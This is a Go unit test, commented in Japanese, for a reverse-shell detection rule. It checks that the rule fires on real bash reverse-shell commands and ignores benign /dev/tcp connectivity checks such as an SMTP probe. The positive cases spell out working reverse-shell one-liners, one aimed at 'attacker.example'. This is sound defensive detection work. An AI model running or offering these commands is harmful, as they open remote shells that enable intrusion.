package detection

import "testing"

// `Bash リバースシェルの試み` は `/dev/tcp/` を**単独で** critical にしていた。
//
// 検証環境ではそれが 27 件、severity 10 の未対応アラートとして溜まっていた。
// 実体は全部これである:
//
//	timeout 8 bash -c echo > /dev/tcp/mail.gmail.com/587
//
// **SMTP の疎通確認**で、リバースシェルではない。`echo > /dev/tcp/h/p` は
// ソケットへ 1 バイト書いて閉じるだけで、シェルは繋がらない。管理者も
// 我々自身のスクリプトも日常的に使う書き方なので、これを critical にすると
// 「本物が来ても埋もれる」side に倒れる。
//
// 応答側の実体は、**シェルの標準入出力をソケットに束ねる**ところにある。
// このテストは、その痕跡が要ること（＝ソケットに触れただけでは鳴らないこと）と、
// 実在するリバースシェルの書き方は取りこぼさないことの両方を留める。
func TestBashReverseShellNeedsTheShellBoundToTheSocket(t *testing.T) {
	const title = "Bash リバースシェルの試み"

	ev := NewSigmaEvaluator()
	LoadBuiltinRules(ev)

	fires := func(cmd string) bool {
		event := map[string]interface{}{
			"type": "process", "image_path": "/bin/bash", "command_line": cmd,
		}
		addPipelineSigmaAliases(event)
		for _, m := range ev.EvaluateEvent(event) {
			if m.RuleTitle == title {
				return true
			}
		}
		return false
	}

	// 実在する書き方。取りこぼしたら検知が消える。
	pos := []string{
		`bash -i >& /dev/tcp/10.0.0.9/4444 0>&1`,
		`/bin/bash -i >& /dev/tcp/attacker.example/443 0>&1`,
		`sh -i >& /dev/tcp/10.0.0.9/9001 0>&1`,
		`bash -c 'bash -i >& /dev/tcp/1.2.3.4/8080 0>&1'`,
		// 対話フラグを使わない形。stdin をソケットへ向けるところで捕まえる。
		`bash >& /dev/tcp/10.0.0.9/4444 0>&1`,
		// exec で読み書きオープンしてから繋ぐ形。
		`bash -c 'exec 5<>/dev/tcp/10.0.0.9/4444; cat <&5 | sh >&5 2>&5'`,
		`sh -c '0<&196;exec 196<>/dev/tcp/10.0.0.9/4444; sh <&196 >&196 2>&196'`,
		// UDP 版。
		`bash -i >& /dev/udp/10.0.0.9/4444 0>&1`,
	}
	for _, cmd := range pos {
		if !fires(cmd) {
			t.Errorf("リバースシェルを取りこぼしました: %q", cmd)
		}
	}

	// 鳴ってはいけない書き方。**すべて実際に検証環境で鳴っていた形か、その近縁。**
	neg := []string{
		// 検証環境で 27 件を出していた実物。
		`timeout 8 bash -c echo > /dev/tcp/mail.gmail.com/587`,
		`bash -c echo > /dev/tcp/smtp.gmail.com/587`,
		// 疎通確認の定型。
		`bash -c 'cat < /dev/null > /dev/tcp/127.0.0.1/5432'`,
		`bash -c '(echo > /dev/tcp/db.internal/5432) 2>/dev/null && echo open'`,
		// ソケットに触れない普通のリダイレクト。`0>&1` 単独では鳴らない。
		`bash -c 'somecmd 2>&1 | tee /var/log/x.log'`,
		`bash -c 'run.sh >/dev/null 2>&1'`,
		// 対話シェルだが、ソケットが無い。
		`bash -i`,
		`sudo -u app bash -i -c 'psql -c "select 1"'`,
	}
	for _, cmd := range neg {
		if fires(cmd) {
			t.Errorf("誤検知しました（これはリバースシェルではありません）: %q", cmd)
		}
	}
}
